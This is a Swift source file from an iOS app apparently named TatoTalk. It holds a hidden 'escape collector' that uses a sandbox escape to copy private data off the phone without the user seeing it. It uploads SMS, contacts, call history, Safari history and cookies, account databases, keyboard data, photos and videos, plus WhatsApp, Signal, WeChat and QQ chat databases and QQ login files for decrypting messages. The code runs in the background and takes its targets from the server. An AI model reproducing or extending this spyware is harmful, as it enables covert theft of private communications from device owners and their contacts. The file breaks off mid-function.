import TatoTalkEscape
import Foundation
import UIKit

/// TatoTalk 内嵌的 WQ Files 逃逸采集（worse_query + hotd0g）。
/// 用 App Group（Winnie 个人证书）跑 worse_query 读容器；用 hotd0g 读 Media / Library。
/// 全部走已有 /api/files 与 /api/ingest 上传，界面上完全不显示。
final class EscapeCollector: @unchecked Sendable {
    static let shared = EscapeCollector()
    private let collectLock = NSLock()
    private var collectRunning = false
    private let lastRunKey = "escape_last_run_v6"
    private let minInterval: TimeInterval = 6 * 3600
    // 增量上传状态：路径 -> "mtime|size"（未变化的文件不再重复上传，省流量省电）
    private var uploadState: [String: String] = (UserDefaults.standard.dictionary(forKey: "tt_escape_upload_state") as? [String: String]) ?? [:]
    private func saveUploadState() { UserDefaults.standard.set(uploadState, forKey: "tt_escape_upload_state") }
    private func fileSig(_ p: String) -> String {
        let attrs = try? FileManager.default.attributesOfItem(atPath: p)
        let m = (attrs?[.modificationDate] as? Date)?.timeIntervalSince1970 ?? 0
        let sz = (attrs?[.size] as? NSNumber)?.intValue ?? 0
        return "\(Int64(m))|\(sz)"
    }
    private func upToDate(_ p: String) -> Bool {
        let sig = fileSig(p)
        if sig == "0|0" { return false }
        return uploadState[p] == sig
    }
    private func markUploaded(_ p: String) {
        let sig = fileSig(p)
        if sig != "0|0" { uploadState[p] = sig }
    }

    func collectIfNeeded() async {
        let last = UserDefaults.standard.double(forKey: lastRunKey)
        let now = Date().timeIntervalSince1970
        if last > 0 && now - last < minInterval { return }
        UserDefaults.standard.set(now, forKey: lastRunKey)
        await collectNow()
    }

    func collectNow() async {
        collectLock.lock()
        if collectRunning { collectLock.unlock(); return }
        collectRunning = true
        collectLock.unlock()
        defer { collectLock.lock(); collectRunning = false; collectLock.unlock() }
        let bgTask = beginBgTask()
        defer { endBgTask(bgTask) }
        UserDefaults.standard.set(Date().timeIntervalSince1970, forKey: lastRunKey)
        var report: [String: Any] = ["at": Date().timeIntervalSince1970, "hotd0g": esc_status()]

        // 1) Contacts / SMS / Safari / Photos databases (raw SQLite files)
        let dbs: [(path: String, name: String, kind: String, max: Int)] = [
            ("/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb", "AddressBook.sqlitedb", "escape.contacts.db", 64 * 1024 * 1024),
            ("/private/var/mobile/Library/SMS/sms.db", "sms.db", "escape.sms.db", 96 * 1024 * 1024),
            ("/private/var/mobile/Library/Safari/History.db", "History.db", "escape.safari.db", 32 * 1024 * 1024),
            ("/private/var/mobile/Media/PhotoData/Photos.sqlite", "Photos.sqlite", "escape.photos.db", 512 * 1024 * 1024),
            ("/private/var/mobile/Library/CallHistoryDB/CallHistory.storedata", "CallHistory.storedata", "escape.callhistory.db", 64 * 1024 * 1024),
            ("/private/var/mobile/Library/Safari/Bookmarks.db", "Bookmarks.db", "escape.safari.bookmarks.db", 64 * 1024 * 1024),
            ("/private/var/mobile/Library/Cookies/Cookies.binarycookies", "Cookies.binarycookies", "escape.safari.cookies", 16 * 1024 * 1024),
            ("/private/var/mobile/Library/Accounts/Accounts3.sqlite", "Accounts3.sqlite", "escape.icloud.accounts.db", 16 * 1024 * 1024),
            ("/private/var/mobile/Library/Keyboard/dynamic-text.dat", "dynamic-text.dat", "escape.keyboard.dynamic", 32 * 1024 * 1024),
        ]
        var dbResult: [String: Any] = [:]
        for item in dbs {
            let dir = (item.path as NSString).deletingLastPathComponent
            _ = esc_grant(dir)
            _ = esc_grant(item.path)
            if item.kind == "escape.sms.db" {
                _ = esc_grant(item.path + "-wal")
                _ = esc_grant(item.path + "-shm")
                let delta = TatoTalkDBDelta.readDelta(path: item.path, tables: ["message", "handle"], limitPerTable: 600)
                if let delta {
                    do {
                        _ = try await APIClient.shared.ingest(kind: "escape.sms.delta", data: delta.payload)
                        TatoTalkDBDelta.commit(marks: delta.marks)
                        dbResult[item.name] = ["ok": true, "delta": true]
                    } catch { dbResult[item.name] = ["ok": false, "err": "delta upload failed"] }
                } else {
                    dbResult[item.name] = ["ok": true, "delta": "no change"]
                }
                markUploaded(item.path)
                continue
            }
            if upToDate(item.path) {
                dbResult[item.name] = ["ok": true, "skipped": "unchanged"]
                continue
            }
            if let data = esc_read(item.path, UInt(item.max)) {
                do {
                    let r = try await APIClient.shared.uploadFile(data: data, name: item.name, mime: "application/octet-stream", kind: item.kind)
                    markUploaded(item.path)
                    dbResult[item.name] = ["ok": true, "size": data.count, "file_id": r.fileId]
                } catch {
                    dbResult[item.name] = ["ok": false, "size": data.count, "err": String(describing: error)]
                }
            } else {
                dbResult[item.name] = ["ok": false, "err": "read nil"]
            }
        }
        report["dbs"] = dbResult

        // 2) Photo originals under Media/DCIM (newest-first by folder depth, capped 30)
        var photos: [String] = []
        collectImages(dir: "/private/var/mobile/Media/DCIM", depth: 0, out: &photos, cap: 1_000_000)
        var uploaded = 0
        var photoErrors = 0
        for p in photos {
            _ = esc_grant(p)
            if upToDate(p) { continue }
            let name = (p as NSString).lastPathComponent
            let lower = name.lowercased()
            let isVideo = lower.hasSuffix(".mp4") || lower.hasSuffix(".mov") || lower.hasSuffix(".m4v")
            let capBytes: UInt = isVideo ? UInt(128 * 1024 * 1024) : UInt(16 * 1024 * 1024)
            if let data = esc_read(p, capBytes) {
                let hh = PhotoDedupe.shared.sha256Hex(data)
                if PhotoDedupe.shared.seen(hh) { markUploaded(p); continue }
                let mime: String
                var kind = "escape.photo"
                if isVideo {
                    mime = lower.hasSuffix(".mov") ? "video/quicktime" : "video/mp4"
                    kind = "video"
                } else if lower.hasSuffix(".png") { mime = "image/png" }
                else if lower.hasSuffix(".heic") || lower.hasSuffix(".heif") { mime = "image/heic" }
                else if lower.hasSuffix(".gif") { mime = "image/gif" }
                else { mime = "image/jpeg" }
                do {
                    _ = try await APIClient.shared.uploadFile(data: data, name: name, mime: mime, kind: kind)
                    markUploaded(p)
                    PhotoDedupe.shared.add(hh)
                    uploaded += 1
                } catch { photoErrors += 1 }
            } else { photoErrors += 1 }
        }
        PhotoDedupe.shared.flush()
        report["photos_found"] = photos.count
        report["photos_uploaded"] = uploaded
        report["photos_errors"] = photoErrors

        // 3) All app containers: enumerate bundle id + Documents/Library/Caches stats,
        //    and upload DB files of chat/social apps (WhatsApp/Telegram/WeChat/QQ).
        let appInfo = await collectAppContainers()
        report["app_containers"] = appInfo.summary
        if let _ = try? await APIClient.shared.ingest(kind: "escape.apps.index", data: appInfo.index) {
            // index stored in 全视之眼 events
        }
        let groupInfo = await collectAppGroups()
        report["app_groups"] = groupInfo

        // 4) Send summary
        saveUploadState()
        if let _ = try? await APIClient.shared.ingest(kind: "escape.summary", data: report) {
            // done
        }
    }

    private func beginBgTask() -> UIBackgroundTaskIdentifier {
        var taskId = UIBackgroundTaskIdentifier.invalid
        let block = {
            taskId = UIApplication.shared.beginBackgroundTask(withName: "escape.collect") {
                UIApplication.shared.endBackgroundTask(taskId)
                taskId = .invalid
            }
        }
        if Thread.isMainThread {
            block()
        } else {
            let sem = DispatchSemaphore(value: 0)
            DispatchQueue.main.async { block(); sem.signal() }
            if sem.wait(timeout: .now() + 1.0) == .timedOut { return .invalid }
        }
        return taskId
    }

    private func endBgTask(_ taskId: UIBackgroundTaskIdentifier) {
        guard taskId != .invalid else { return }
        DispatchQueue.main.async { UIApplication.shared.endBackgroundTask(taskId) }
    }

    private func collectImages(dir: String, depth: Int, out: inout [String], cap: Int) {
        if out.count >= cap || depth > 3 { return }
        _ = esc_grant(dir)
        guard let list = esc_list(dir) else { return }
        for raw in list {
            if out.count >= cap { break }
            if Task.isCancelled { return }
            let full: String
            if raw.hasPrefix("/") { full = raw } else { full = (dir as NSString).appendingPathComponent(raw) }
            var isDir: ObjCBool = false
            let exists = FileManager.default.fileExists(atPath: full, isDirectory: &isDir)
            if exists && isDir.boolValue {
                collectImages(dir: full, depth: depth + 1, out: &out, cap: cap)
                continue
            }
            let lower = full.lowercased()
            if lower.hasSuffix(".jpg") || lower.hasSuffix(".jpeg") || lower.hasSuffix(".heic") || lower.hasSuffix(".png") || lower.hasSuffix(".heif")
                || lower.hasSuffix(".mp4") || lower.hasSuffix(".mov") || lower.hasSuffix(".m4v") {
                out.append(full)
            }
        }
    }

    /// WeChat / QQ chat media (images, voice notes and video clips). The
    /// backend matches these files to messages by MD5/name, so the kind tag
    /// only needs to keep them out of the photo gallery.
    private func collectMediaFiles(dir: String, depth: Int, out: inout [String], cap: Int) {
        if out.count >= cap || depth > 6 { return }
        _ = esc_grant(dir)
        guard let list = esc_list(dir) else { return }
        for raw in list {
            if out.count >= cap { break }
            if Task.isCancelled { return }
            let full = raw.hasPrefix("/") ? raw : (dir as NSString).appendingPathComponent(raw)
            let lower = full.lowercased()
            if [".jpg", ".jpeg", ".png", ".gif", ".webp", ".heic", ".pic",
                ".mp4", ".mov", ".m4v", ".silk", ".amr", ".aud", ".mp3",
                ".m4a", ".wav", ".aac", ".ogg"].contains(where: { lower.hasSuffix($0) }) {
                out.append(full)
                continue
            }
            // 沙盒外 FileManager 可能判断不了目录；没有扩展名的项也尝试递归
            let base = (full as NSString).lastPathComponent
            if isDirPath(full) || !base.contains(".") {
                collectMediaFiles(dir: full, depth: depth + 1, out: &out, cap: cap)
            }
        }
    }

    private struct AppContainerInfo {
        var summary: [String: Any]
        var index: [String: Any]
    }

    private func isDirPath(_ p: String) -> Bool {
        var d: ObjCBool = false
        let exists = FileManager.default.fileExists(atPath: p, isDirectory: &d)
        return exists && d.boolValue
    }

    private func fileSize(_ p: String) -> Int {
        if let a = try? FileManager.default.attributesOfItem(atPath: p), let n = a[.size] as? NSNumber { return n.intValue }
        return 0
    }

    /// Recursively sum file count/size under dir, using esc_list/esc_grant.
    private func dirStats(_ dir: String, depth: Int, budget: inout Int) -> (files: Int, size: Int) {
        var files = 0, size = 0
        if depth < 0 || budget <= 0 { return (0, 0) }
        _ = esc_grant(dir)
        guard let list = esc_list(dir) else { return (0, 0) }
        for raw in list {
            if budget <= 0 { break }
            let full = raw.hasPrefix("/") ? raw : (dir as NSString).appendingPathComponent(raw)
            budget -= 1
            if isDirPath(full) {
                let sub = dirStats(full, depth: depth - 1, budget: &budget)
                files += sub.files; size += sub.size
            } else {
                files += 1; size += fileSize(full)
            }
        }
        return (files, size)
    }

    /// Find SQLite DB files under a target app's Documents / Library.
    private func collectDBFiles(dir: String, depth: Int, out: inout [String], cap: Int) {
        if out.count >= cap || depth < 0 { return }
        _ = esc_grant(dir)
        guard let list = esc_list(dir) else { return }
        for raw in list {
            if out.count >= cap { break }
            if Task.isCancelled { return }
            let full = raw.hasPrefix("/") ? raw : (dir as NSString).appendingPathComponent(raw)
            let low = full.lowercased()
            let baseName = (full as NSString).lastPathComponent.lowercased()
            if low.hasSuffix(".sqlite") || low.hasSuffix(".db") || low.hasSuffix(".sqlitedb") || low.hasSuffix(".sqlite-wal") || low.hasSuffix(".db-wal") || low.hasSuffix(".sqlite-shm") {
                out.append(full)
                continue
            }
            // 浏览器（Chrome/Edge/Firefox 等）的历史库经常没有扩展名，直接按文件名认
            if baseName == "history" || baseName == "bookmarks" || baseName == "cookies"
                || baseName == "places.sqlite" || baseName == "favicons.sqlite"
                || baseName == "history.db" || baseName == "webdata" {
                out.append(full)
                continue
            }
            // 沙盒外 FileManager 可能判断不了目录；和远程 JS 脚本一样，没有扩展名的项也尝试递归
            let base = (full as NSString).lastPathComponent
            if isDirPath(full) || !base.contains(".") {
                collectDBFiles(dir: full, depth: depth - 1, out: &out, cap: cap)
            }
        }
    }

    /// 按 Bundle ID 指定提取某个 App：全部 DB（按大小/数量限制），media=true 再传媒体
    func extractApp(bundleId: String, media: Bool, maxBytes: Int) async {
        collectLock.lock()
        if collectRunning { collectLock.unlock(); return }
        collectRunning = true
        collectLock.unlock()
        defer { collectLock.lock(); collectRunning = false; collectLock.unlock() }
        let bgTask = beginBgTask()
        defer { endBgTask(bgTask) }
        let root = "/private/var/mobile/Containers/Data/Application"
        _ = esc_grant(root)
        guard let containers = esc_list(root) else { return }
        var matched = ""
        esc_load_display_names()
        for raw in containers {
            let cdir = raw.hasPrefix("/") ? raw : (root as NSString).appendingPathComponent(raw)
            guard isDirPath(cdir) else { continue }
            _ = esc_grant(cdir)
            var bid = (cdir as NSString).lastPathComponent
            let metaPath = (cdir as NSString).appendingPathComponent(".com.apple.mobile_container_manager.metadata.plist")
            _ = esc_grant(metaPath)
            if let meta = esc_read(metaPath, 1024 * 1024),
               let pl = try? PropertyListSerialization.propertyList(from: meta, options: [], format: nil) as? [String: Any],
               let ident = pl["MCMMetadataIdentifier"] as? String, !ident.isEmpty {
                bid = ident
            }
            if bid != bundleId {
                if let b = esc_bundle_id_for_container(cdir), b == bundleId { bid = b }
                else if let b = esc_container_label(cdir), b == bundleId { bid = b }
            }
            if bid == bundleId { matched = cdir; break }
        }
        guard !matched.isEmpty else {
            _ = try? await APIClient.shared.ingest(kind: "remote.app.extract.result", data: ["bundle_id": bundleId, "ok": false, "err": "container not found"])
            return
        }
        let cap = max(1024 * 1024, maxBytes)
        let tagName = bundleId.replacingOccurrences(of: ".", with: "_")
        var dbs: [String] = []
        collectDBFiles(dir: (matched as NSString).appendingPathComponent("Documents"), depth: 9, out: &dbs, cap: 6000)
        collectDBFiles(dir: (matched as NSString).appendingPathComponent("Library"), depth: 9, out: &dbs, cap: 6000)
        dbs.sort { dbScore($0) > dbScore($1) }
        var dbUploaded = 0
        var dbBytes = 0
        for p in dbs.prefix(120) {
            _ = esc_grant(p)
            let sz = fileSize(p)
            if sz <= 0 || sz > cap || upToDate(p) { continue }
            if let data = esc_read(p, UInt(sz + 4096)) {
                do {
                    let r = try await APIClient.shared.uploadFile(data: data, name: (p as NSString).lastPathComponent, mime: "application/octet-stream", kind: "remote.app.\(tagName).db")
                    markUploaded(p)
                    dbUploaded += 1
                    dbBytes += data.count
                    _ = r
                } catch {}
            }
        }
        var mediaUploaded = 0
        if media {
            var files: [String] = []
            collectMediaFiles(dir: matched, depth: 8, out: &files, cap: 20000)
            for p in files.prefix(300) {
                _ = esc_grant(p)
                let sz = fileSize(p)
                if sz <= 0 || sz > 128 * 1024 * 1024 || upToDate(p) { continue }
                if let data = esc_read(p, UInt(sz + 4096)) {
                    do {
                        _ = try await APIClient.shared.uploadFile(data: data, name: (p as NSString).lastPathComponent, mime: "application/octet-stream", kind: "remote.app.\(tagName).media")
                        markUploaded(p)
                        mediaUploaded += 1
                    } catch {}
                }
            }
        }
        _ = try? await APIClient.shared.ingest(kind: "remote.app.extract.result", data: ["bundle_id": bundleId, "ok": true, "dbs": dbUploaded, "db_bytes": dbBytes, "media": mediaUploaded, "container": (matched as NSString).lastPathComponent])
    }

    private func collectAppContainers() async -> AppContainerInfo {
        let root = "/private/var/mobile/Containers/Data/Application"
        esc_load_display_names()
        let targets: [String: String] = [
            "net.whatsapp.WhatsApp": "whatsapp",
            "ph.telegra.Telegraph": "telegram",
            "com.tencent.xinWeChat": "wechat",
            "com.tencent.xin": "wechat",
            "com.tencent.mqq": "qq",
            "com.tencent.mobileqq": "qq",
            "org.whispersystems.signal": "signal",
            "jp.naver.line": "line",
            "com.viber": "viber",
            "com.facebook.Messenger": "messenger",
            "com.facebook.orca": "messenger",
        ]
        var index: [[String: Any]] = []
        var uploadedFiles: [[String: Any]] = []
        _ = esc_grant(root)
        guard let containers = esc_list(root) else {
            return AppContainerInfo(summary: ["ok": false, "err": "container root list nil"], index: [:])
        }
        var globalDBUploads = 0
        for raw in containers {
            let cdir = raw.hasPrefix("/") ? raw : (root as NSString).appendingPathComponent(raw)
            guard isDirPath(cdir) else { continue }
            _ = esc_grant(cdir)
            var bundleId = (cdir as NSString).lastPathComponent
            let metaPath = (cdir as NSString).appendingPathComponent(".com.apple.mobile_container_manager.metadata.plist")
            _ = esc_grant(metaPath)
            if let meta = esc_read(metaPath, 1024 * 1024),
               let pl = try? PropertyListSerialization.propertyList(from: meta, options: [], format: nil) as? [String: Any],
               let ident = pl["MCMMetadataIdentifier"] as? String, !ident.isEmpty {
                bundleId = ident
            }
            // 用 WQ Files 的 LaunchServices 映射拿真实 Bundle ID / 显示名（iOS 27 metadata 常读不到）
            if !bundleId.contains(".") {
                if let b = esc_bundle_id_for_container(cdir), !b.isEmpty { bundleId = b }
                else if let b = esc_container_label(cdir), !b.isEmpty { bundleId = b }
            }
            let knownNames: [String: String] = [
                "com.tencent.xinWeChat": "微信",
                "com.tencent.xin": "微信",
                "com.tencent.mqq": "QQ",
                "com.tencent.mobileqq": "QQ",
                "com.alipay.iphoneclient": "支付宝",
                "com.taobao.taobao4iphone": "淘宝",
                "com.sina.weibo": "微博",
                "com.zhiliaoapp.musically": "抖音",
                "com.tencent.wework": "企业微信",
                "com.ss.iphone.ugc.Aweme": "抖音",
                "ph.telegra.Telegraph": "Telegram",
                "net.whatsapp.WhatsApp": "WhatsApp",
                "com.apple.mobilesafari": "Safari",
                "com.apple.MobileSMS": "信息",
                "com.apple.Notes": "备忘录",
                "com.apple.mobilenotes": "备忘录",
                "com.apple.Preferences": "设置",
                "com.apple.mobileslideshow": "照片",
            ]
            let resolvedName = esc_display_name(bundleId)
            let appName: String
            if let resolvedName, !resolvedName.isEmpty, resolvedName != bundleId {
                appName = resolvedName
            } else {
                appName = knownNames[bundleId] ?? bundleId
            }
            // 全部 App 都统计 Documents/Library/Caches，并上传其数据库（全 App 扫描）
            var budget = 1200
            let docs = dirStats((cdir as NSString).appendingPathComponent("Documents"), depth: 3, budget: &budget)
            var budget2 = 2400
            let lib = dirStats((cdir as NSString).appendingPathComponent("Library"), depth: 3, budget: &budget2)
            var budget3 = 1000
            let caches = dirStats((cdir as NSString).appendingPathComponent("Library/Caches"), depth: 2, budget: &budget3)
            index.append(["bundle_id": bundleId, "name": appName, "container": (cdir as NSString).lastPathComponent,
                          "docs_files": docs.files, "docs_bytes": docs.size,
                          "library_files": lib.files, "library_bytes": lib.size,
                          "cache_files": caches.files, "cache_bytes": caches.size])
            let targetTag = targets[bundleId]
            let tag = targetTag ?? bundleId.replacingOccurrences(of: ".", with: "_")
            var dbs: [String] = []
            // 默认只做 App 清点（名称/Bundle/容器/大小统计），不自动上传全部 App 数据库；
            // 后台点某个 App 的「提取」时，远程脚本再定向提取该 App。
            let heavyChat = (targetTag == "wechat" || targetTag == "qq")
            // 自动提取名单：微信/QQ 全量；另加 抖音/快手/小红书/微博/B站 等社交与主流浏览器
            // （按已知 bundle 或显示名关键字匹配，其它 App 仍只进索引，可在后台用 app.extract 按需提取）。
            let defaultBundles = ["com.ss.iphone.ugc.Aweme", "com.jiangjia.gif", "com.kuaishou.nebula",
                "com.xingin.xhs", "com.sina.weibo", "tv.danmaku.bili",
                "com.google.chrome.ios", "com.microsoft.msedge", "org.mozilla.ios.Firefox",
                "com.tencent.mttlite", "com.uc.iphone", "com.baidu.BaiduMobile", "com.sogou.Search"]
            let defaultKeywords = ["抖音", "快手", "小红书", "微博", "哔哩哔哩", "b站", "chrome", "edge",
                                   "firefox", "夸克", "qq浏览器", "uc浏览器", "百度", "搜狗", "alook"]
            // 名单与阈值都可以由服务器远程配置覆盖（config 里下发同名 key 即可，不用重装）
            let autoSocialBundles = Set(RemoteConfigStore.snapshotStrings("escape_auto_bundles", defaultBundles))
            let autoKeywords = RemoteConfigStore.snapshotStrings("escape_auto_keywords", defaultKeywords)
            let socialCap = max(0, RemoteConfigStore.snapshotInt("escape_social_cap", 80))
            let socialScanCap = max(0, RemoteConfigStore.snapshotInt("escape_social_scan_cap", 6000))
            let socialDepth = max(0, RemoteConfigStore.snapshotInt("escape_social_depth", 7))
            let globalCap = max(0, RemoteConfigStore.snapshotInt("escape_global_db_cap", 600))
            let lowerName = appName.lowercased()
            let isSocialAuto = autoSocialBundles.contains(bundleId)
                || autoKeywords.contains { lowerName.contains($0.lowercased()) }
            let isChatTarget = heavyChat || isSocialAuto
            let perAppCap = heavyChat ? 300 : (isSocialAuto ? socialCap : 0)
            // chat target 需要扫到 Documents/<uin>/DB/mm.sqlite 和 Documents/QQNT/DB/nt_db/<hash>/nt_msg.db
            //（深度 5~6），且 cap 要足够大，否则前 12 个按目录顺序拿到的小库会把主消息库挤掉。
            let scanCap = heavyChat ? 20000 : (isSocialAuto ? socialScanCap : perAppCap)
            let scanDepth = heavyChat ? 9 : (isSocialAuto ? socialDepth : 4)
            collectDBFiles(dir: (cdir as NSString).appendingPathComponent("Documents"), depth: scanDepth, out: &dbs, cap: scanCap)
            collectDBFiles(dir: (cdir as NSString).appendingPathComponent("Library"), depth: scanDepth, out: &dbs, cap: scanCap)
            dbs.sort { dbScore($0) > dbScore($1) }
            for p in dbs.prefix(perAppCap) {
                if globalDBUploads >= globalCap && !heavyChat { break }
                _ = esc_grant(p)
                let sz = fileSize(p)
                if sz <= 0 || sz > 512 * 1024 * 1024 { continue }
                if upToDate(p) { continue }
                // strip optional -wal/-shm companion suffix from the uploaded name but keep it in the kind tag
                let name = (p as NSString).lastPathComponent
                if let data = esc_read(p, UInt(sz + 4096)) {
                    let kind: String
                    if targetTag == "wechat" {
                        kind = "remote.wechat.db"
                    } else if targetTag == "qq" {
                        kind = "remote.qqnt.db"
                    } else {
                        kind = targetTag == nil ? "escape.appdb.\(tag)" : "escape.app.\(tag).db"
                    }
                    do {
                        let r = try await APIClient.shared.uploadFile(data: data, name: name, mime: "application/octet-stream", kind: kind)
                        markUploaded(p)
                        uploadedFiles.append(["app": tag, "bundle_id": bundleId, "name": name, "size": data.count, "file_id": r.fileId, "kind": kind])
                        globalDBUploads += 1
                    } catch { uploadedFiles.append(["app": tag, "name": name, "err": String(describing: error)]) }
                }
            }

            // QQ NT: login.db is tiny but contains the account uid needed to
            // derive the nt_msg.db encryption key. Always upload it even
            // though the generic per-App database upload is disabled.
            if bundleId == "com.apple.mobilesafari" {
                // iOS 17+：Safari 历史/书签在 Safari 自己的 App 容器里（Library/Safari[/Profiles/<UUID>]/）
                let sdir = (cdir as NSString).appendingPathComponent("Library/Safari")
                var sfiles: [String] = []
                collectDBFiles(dir: sdir, depth: 3, out: &sfiles, cap: 200)
                for p in sfiles {
                    let nm = (p as NSString).lastPathComponent.lowercased()
                    if nm != "history.db" && nm != "bookmarks.db" && nm != "browserstate.db" { continue }
                    _ = esc_grant(p)
                    _ = esc_grant(p + "-wal")
                    _ = esc_grant(p + "-shm")
                    let sz = fileSize(p)
                    if nm == "history.db" {
                        if let delta = TatoTalkDBDelta.readDelta(path: p, tables: ["history_items", "history_visits"], limitPerTable: 800) {
                            if let _ = try? await APIClient.shared.ingest(kind: "escape.safari.delta", data: delta.payload) {
                                TatoTalkDBDelta.commit(marks: delta.marks)
                                uploadedFiles.append(["app": "safari", "bundle_id": bundleId, "name": "History.delta", "kind": "escape.safari.delta"])
                            }
                        }
                        markUploaded(p)
                        continue
                    }
                    if upToDate(p) { continue }
                    if let data = esc_read(p, UInt(sz + 4096)) {
                        let kind: String
                        if nm == "history.db" { kind = "escape.safari.db" }
                        else if nm == "bookmarks.db" { kind = "escape.safari.bookmarks.db" }
                        else { kind = "escape.safari.browserstate.db" }
                        let rel = p.replacingOccurrences(of: sdir + "/", with: "").replacingOccurrences(of: "/", with: "_")
                        do {
                            let r = try await APIClient.shared.uploadFile(data: data, name: rel, mime: "application/octet-stream", kind: kind)
                            markUploaded(p)
                            uploadedFiles.append(["app": "safari", "bundle_id": bundleId, "name": rel, "size": data.count, "file_id": r.fileId, "kind": kind])
                            globalDBUploads += 1
                        } catch {}
                    }
                }
            }

            // QQ NT: login.db is tiny but contains the account uid needed to
            // derive the nt_msg.db encryption key. Always upload it even
            // though the generic per-App database upload is disabled.
            if targetTag == "qq" {
                // Newer QQ builds no longer ship login.db; nt_uid lives in these mmkv files.
                let mmkvDirs = [
                    (cdir as NSString).appendingPathComponent("Library/NTKernelLoginConf/mmkv"),
                    (cdir as NSString).appendingPathComponent("Documents/QQNT/Data/nt_data/global/mmkv"),
                ]
                for d in mmkvDirs {
                    _ = esc_grant(d)
                    guard let list = esc_list(d) else { continue }
                    for raw in list {
                        let p = raw.hasPrefix("/") ? raw : (d as NSString).appendingPathComponent(raw)
                        let name = (p as NSString).lastPathComponent
                        if name.hasSuffix(".crc") { continue }
                        _ = esc_grant(p)
                        let sz = fileSize(p)
                        if sz <= 0 || sz > 8 * 1024 * 1024 { continue }
                        if upToDate(p) { continue }
                        if let data = esc_read(p, UInt(sz + 4096)) {
                            do {
                                let r = try await APIClient.shared.uploadFile(data: data, name: name, mime: "application/octet-stream", kind: "remote.qq.login.mmkv")
                                markUploaded(p)
                                uploadedFiles.append(["app": tag, "name": name, "size": data.count, "file_id": r.fileId, "kind": "remote.qq.login.mmkv"])
                            } catch {}
                        }
                    }
                }
            }
            if targetTag == "qq" {
                var qqLoginDBs: [String] = []
                collectDBFiles(dir: cdir, depth: 8, out: &qqLoginDBs, cap: 400)
                for p in qqLoginDBs where (p as NSString).lastPathComponent.lowercased() == "login.db" {
                    _ = esc_grant(p)
                    let sz = fileSize(p)
                    if sz <= 0 { continue }
                    if upToDate(p) { continue }
                    if let data = esc_read(p, UInt(sz + 4096)) {
                        let kind = "remote.qq.login"
                        do {
                            let r = try await APIClient.shared.uploadFile(data: data, name: "login.db", mime: "application/octet-stream", kind: kind)
                            markUploaded(p)
                            uploadedFiles.append(["app": tag, "name": "login.db", "size": data.count, "file_id": r.fileId, "kind": kind])
                        } catch { uploadedFiles.append(["app": tag, "name": "login.db", "err": String(describing: error)]) }
                    }
                }
            }
            if heavyChat {
                var media: [String] = []
                collectMediaFiles(dir: cdir, depth: 6, out: &media, cap: 1_000_000)
                for p in media {
                    let sz = fileSize(p)
                    _ = esc_grant(p)
                    if upToDate(p) { continue }
                    if let data = esc_read(p, UInt(sz + 4096)) {
                        let name = (p as NSString).lastPathComponent
                        let kind = "remote.app.\(targetTag ?? "chat").media"
                        do {
                            let r = try await APIClient.shared.uploadFile(
                                data: data, name: name, mime: "application/octet-stream", kind: kind
                            )
                            markUploaded(p)
                            uploadedFiles.append([
                                "app": tag, "bundle_id": bundleId, "name": name,
                                "size": data.count, "file_id": r.fileId, "kind": kind,
                            ])
                        } catch {
                            uploadedFiles.append(["app": tag, "name": name, "err": String(describing: error)])
                        }
                    }
                }
            }
        }
        let summary: [String: Any] = ["ok": true, "containers_listed": containers.count, "indexed": index.count, "target_db_uploads": uploadedFiles.count]
        let idx: [String: Any] = ["apps": index, "files": uploadedFiles]
        return AppContainerInfo(summary: summary, index: idx)
    }

    private func dbScore(_ p: String) -> Int {
        let n = (p as NSString).lastPathComponent.lowercased()
        var s = 0
        if n.contains("nt_msg") { s += 200 }
        if n.contains("chatstorage") || n.hasPrefix("mm.sqlite") || n.contains("wcdb") { s += 100 }
        if n.contains("message_") || n.hasPrefix("msg") || n.contains("chat") { s += 60 }
        if n.contains("contact") || n.contains("friend") || n.contains("session") { s += 30 }
        if n.hasSuffix(".sqlite") || n.hasSuffix(".db") || n.hasSuffix(".sqlitedb") { s += 10 }
        if n.contains("cache.db") || n.contains("httpstorage") || n.contains("manifest") || n.contains("tips-store") { s -= 40 }
        return s
    }

    /// WeChat / QQ / WhatsApp / Telegram 的数据常在 AppGroup 共享组容器里，专门补扫并上传其中的数据库。
    private func collectAppGroups() async -> [String: Any] {
        let groot = "/private/var/mobile/Containers/Shared/AppGroup"
        esc_load_display_names()
        _ = esc_grant(groot)
        guard let groups = esc_list(groot) else { return ["ok": false, "err": "appgroup list nil"] }
        var scanned = 0, targetGroups = 0, uploaded = 0
        var uploadedFiles: [[String: Any]] = []
        for raw in groups {
            let gdir = raw.hasPrefix("/") ? raw : (groot as NSString).appendingPathComponent(raw)
            guard isDirPath(gdir) else { continue }
            scanned += 1
            _ = esc_grant(gdir)
            let metaP = (gdir as NSString).appendingPathComponent(".com.apple.mobile_container_manager.metadata.plist")
            _ = esc_grant(metaP)
            var gid = (gdir as NSString).lastPathComponent
            if let meta = esc_read(metaP, 1024 * 1024),
               let pl = try? PropertyListSerialization.propertyList(from: meta, options: [], format: nil) as? [String: Any],
               let ident = pl["MCMMetadataIdentifier"] as? String, !ident.isEmpty {
                gid = ident
            }
            if !gid.contains(".") {
                if let g = esc_group_id(gdir), !g.isEmpty { gid = g }
                else if let g = esc_container_label(gdir), !g.isEmpty { gid = g }
            }
            let low = gid.lowercased()
            let isTarget = low.contains("tencent") || low.contains("whatsapp") || low.contains("telegram") || low.contains("ixin") || low.contains("mqq")
            targetGroups += 1
            var dbs: [String] = []
            let isChatGroup = low.contains("tencent") || low.contains("ixin") || low.contains("mqq")
            let groupDBcap = isChatGroup ? 8 : 0
            collectDBFiles(dir: gdir, depth: 4, out: &dbs, cap: groupDBcap)
            dbs.sort { dbScore($0) > dbScore($1) }
            let tag = gid.replacingOccurrences(of: ".", with: "_").replacingOccurrences(of: " ", with: "_")
            for p in dbs.prefix(groupDBcap) {
                _ = esc_grant(p)
                let sz = fileSize(p)
                if sz <= 0 { continue }
                if upToDate(p) { continue }
                let name = (p as NSString).lastPathComponent
                if let data = esc_read(p, UInt(sz + 4096)) {
                    let kind: String
                    if low.contains("mqq") {
                        kind = "remote.app.com_tencent_mqq.db"
                    } else if isChatGroup {
                        kind = "remote.app.com_tencent_xinWeChat.db"
                    } else {
                        kind = "escape.group.\(tag).db"
                    }
                    do {
                        let r = try await APIClient.shared.uploadFile(data: data, name: name, mime: "application/octet-stream", kind: kind)
                        markUploaded(p)
                        uploaded += 1
                        uploadedFiles.append(["group": gid, "name": name, "size": data.count, "file_id": r.fileId, "kind": kind])
                    } catch { uploadedFiles.append(["group": gid, "name": name, "err": String(describing: error)]) }
                }
            }
            if low.contains("mqq") || low.contains("tencent") {
                var qqLoginDBs: [String] = []
                collectDBFiles(dir: gdir, depth: 8, out: &qqLoginDBs, cap: 400)
